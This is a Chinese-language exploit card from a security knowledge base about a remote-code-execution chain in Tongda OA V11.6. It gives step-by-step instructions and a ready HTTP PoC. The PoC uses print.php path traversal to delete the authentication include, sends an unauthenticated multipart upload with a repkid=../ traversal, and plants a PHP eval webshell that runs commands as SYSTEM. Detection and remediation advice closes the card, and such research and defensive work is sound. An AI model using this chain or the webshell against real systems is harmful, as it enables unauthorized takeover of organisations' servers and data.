---
id: web-php-rce-tongda-oa-v116-file-delete-auth-upload-traversal
title: 通达OA V11.6 任意文件删除删掉 inc/auth.inc.php 使 upload.php 未授权，再用 repkid=../ 穿越把 _shell.php 写进 webroot
type: scenario
domain: web
path: web/php/rce
technique: tongda-oa-file-delete-auth-include-upload-traversal-rce
tags:
- php
- oa
- tongda
- file-delete
- auth-bypass
- file-upload
- path-traversal
- rce
- windows
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-20'
updated: '2026-11-20'
affected_versions: 通达OA V11.6
verification:
  verified_by: verifier-V975
  verified_at: '2026-11-20T21:06:47+08:00'
  notes: 已对照原文及3张图核对：print.php guid 拼接+unlink、include_once auth.inc.php 删除后 fail-open、upload.php else 分支 repkid 前缀穿越与响应 new_name=../../../_shell.php、whoami 返回 SYSTEM 均一致；修正 PoC 上传文件名——代码会拼 repkid+"_"+文件名，原文 new_name 为 _shell.php 说明上传名应为 shell.php（原卡写成 _shell.php 会得到 __shell.php），filetype 示例改为中性值；affected_versions 按原文设置 V11.6；未实机复现
url: /docs/web/php/rce/web-php-rce-tongda-oa-v116-file-delete-auth-upload-traversal/
draft: false
kb_aliases:
- 通达OA 2020 HW 0day
- print.php guid 任意文件删除
- data_center/utils/upload.php 未授权上传
- auth.inc.php 删除致鉴权失效
- repkid 目录穿越上传
- 通达OA V11.6 getshell
---

## 一句话结论

通达OA V11.6 的 `module/appbuilder/assets/print.php` 把 `guid` 直接拼到日志目录后 `unlink`，可用 `../` 删除任意文件；删掉上传点 `general/data_center/utils/upload.php` 开头 `include_once` 的 `inc/auth.inc.php` 后，include 失败但脚本继续执行，上传点失去鉴权；再在 multipart 中传 `action=upload`、`filetype` 为非 xls/img、`repkid=../../../`，`repkid` 会被拼成落盘文件名的前缀并穿越目录，最终把 `_shell.php` 写进 webroot，访问即可命令执行（案例为 SYSTEM 权限）。

## 原理

- **任意文件删除**：`print.php` 中 `$s_tmp = __DIR__ . "/../../../../logs/appbuilder/logs" . "/" . $_GET["guid"]`，随后 `file_exists($s_tmp)` 成立就 `unlink($s_tmp)`；`guid` 未做 `basename`/规范化，传 `../../../webroot/inc/auth.inc.php` 即可跳出日志目录删除 Web 目录下的认证包含文件。删除前还会 `unserialize(file_get_contents($s_tmp))`，因此目标文件需存在且可读（本链利用的是可读的 PHP 认证文件）。
- **删认证文件导致鉴权失效**：上传点第三行 `include_once "inc/auth.inc.php";` 原本负责会话与权限校验。文件被删除后，PHP 的 `include_once` 只产生警告并返回 false，脚本继续向下执行——鉴权代码根本没机会运行，上传点变成未授权。这是“鉴权依赖可被删除的外部文件”的典型 fail-open。
- **上传分支与穿越**：上传代码先判断 `$action == "upload"`；`filetype` 为 `xls`/`img` 时写入 `data_center/templates` 或 `images`（这两个目录直接访问 403），所以选其它值进入 `else` 分支，目录为 `MYOA_ATTACH_PATH/data_center/attachment/`。不传 `from_rep` 时执行 `$s_n = $_FILES["FILE1"]["name"]; if ($s_n[0] != "{") { $s_n = $repkid . "_" . $s_n; } move_uploaded_file(tmp_name, $uploaddir . $s_n);`。
- **为什么能写到 webroot**：`$repkid` 来自请求变量（表单字段 `repkid`），被直接作为文件名前缀；传 `../../../` 时最终路径为 `uploaddir . "../../../_shell.php"`，按路径解析回到 webroot，落地文件名为 `_shell.php`（前缀 `_` 由拼接产生）。响应里的 `new_name` 会回显最终文件名，便于确认。
- **为什么是 RCE**：webroot 下的 `.php` 由 Web 服务器解析，上传内容为一句话/冰蝎马即可执行系统命令；案例中 Windows 环境返回 `nt authority\system`，与 Web 服务进程权限一致。

## 触发条件

- 目标为通达OA V11.6（原文影响范围），`module/appbuilder/assets/print.php` 与 `general/data_center/utils/upload.php` 可访问。
- `guid` 路径穿越可行，且 `inc/auth.inc.php` 存在、可读、可删（Web 进程对 Web 目录有写/删权限）。
- 上传点使用 `include_once` 做鉴权且失败不终止；`MYOA_ATTACH_PATH` 到 webroot 的相对层级与 `repkid` 的 `../` 数量匹配。
- Web 服务器解析 webroot 下的 PHP；上传目录可写。
- 删除核心认证文件可能影响业务，测试前备份、测试后恢复。

## 利用步骤

1. 确认版本与路径：访问 `/module/appbuilder/assets/print.php`、`/general/data_center/utils/upload.php` 是否存在。
2. 删除认证文件：`GET /module/appbuilder/assets/print.php?guid=../../../webroot/inc/auth.inc.php`；根据实际部署调整 `../` 层级，返回非“未知参数”通常表示路径存在并被删除。
3. 构造 multipart 上传：`action=upload`、`filetype=other`（任意非 xls/img 值），`repkid=../../../`，文件字段名为 `FILE1`、上传文件名要求不以 `{` 开头（如 `shell.php`，落盘时会被拼成 `_shell.php`），内容为 WebShell 代码。
4. 读取响应中的 `new_name`（如 `../../../_shell.php`），确认落地位置；访问 `http://target/_shell.php?cmd=whoami` 验证执行。
5. 按授权范围取证；测试结束恢复被删的 `auth.inc.php`（从备份/安装包还原），避免目标业务持续异常。
6. 若层级不匹配导致文件落到非预期目录，调整 `repkid` 的 `../` 数量或结合响应路径校正。

## PoC

```http
# 1) 删除上传点依赖的认证文件
GET /module/appbuilder/assets/print.php?guid=../../../webroot/inc/auth.inc.php HTTP/1.1
Host: target

# 2) 未授权上传，repkid 作为文件名前缀穿越到 webroot
POST /general/data_center/utils/upload.php HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary

------WebKitFormBoundary
Content-Disposition: form-data; name="action"

upload
------WebKitFormBoundary
Content-Disposition: form-data; name="filetype"

other
------WebKitFormBoundary
Content-Disposition: form-data; name="repkid"

../../../
------WebKitFormBoundary
Content-Disposition: form-data; name="FILE1"; filename="shell.php"
Content-Type: application/octet-stream

<?php @eval($_POST['cmd']);?>
------WebKitFormBoundary--
```

```text
# 3) 访问落地文件
GET /_shell.php?cmd=whoami
# 响应：nt authority\system
```

## 变体与关联

- **删除其它文件**：同一任意文件删除点可删安装锁文件、其它鉴权包含或配置文件；删除前注意 `unserialize` 要求文件可读，二进制文件可能报错但不影响 `unlink` 前的中断逻辑（需实测）。
- **上传分支变体**：`filetype=xls/img` 的目录 403，但若能绕过目录访问限制也可用；`from_rep` 分支会对 `$repkid` 做 `GetRepKIDBySendId` 等处理，攻击面不同。
- **平台差异**：Windows 路径分隔符与跳转层级和 Linux 不同，`repkid` 的层级按部署调整；Windows 下 SYSTEM 权限常见，Linux 下为 Web 用户。
- **关联卡**：通达OA 其它入口的 RCE/文件包含见 [[web-php-rce-tongda-oa-api-ali-upload-work-php-json-eval-iconv]]、[[web-php-rce-tongda-oa-appbuilder-getdata-portal-eval]]、[[web-php-file-inclusion-tongda-oa-any-user-login-lfi-getshell]]。
- **边界**：目标已打补丁（`guid` 做 basename/白名单、上传点不依赖可删文件做鉴权）、Web 进程无删除权限、或上传目录不在 Web 根内时，本链不成立。

## 检测与防御

- **修复**：升级通达OA 修复版本；`print.php` 对 `guid` 做 `basename` 与固定目录前缀校验（`realpath` 后 `startsWith`），只允许删除日志目录内文件；上传点鉴权改为不可删除的代码内校验（fail-closed），上传目录移出 Web 根或禁止脚本执行。
- **权限**：Web 进程对 Web 目录最小写权限，禁止删除 PHP 代码与配置。
- **检测**：`guid` 参数出现 `../`、`..%2f`；`auth.inc.php` 等核心文件的完整性监控/删除告警；`data_center/utils/upload.php` 在未登录会话下的 multipart 请求；webroot 新增 `_*.php` 文件与随后的命令参数访问。
- **应急**：发现认证文件被删立即从备份恢复并排查同时间段上传文件。
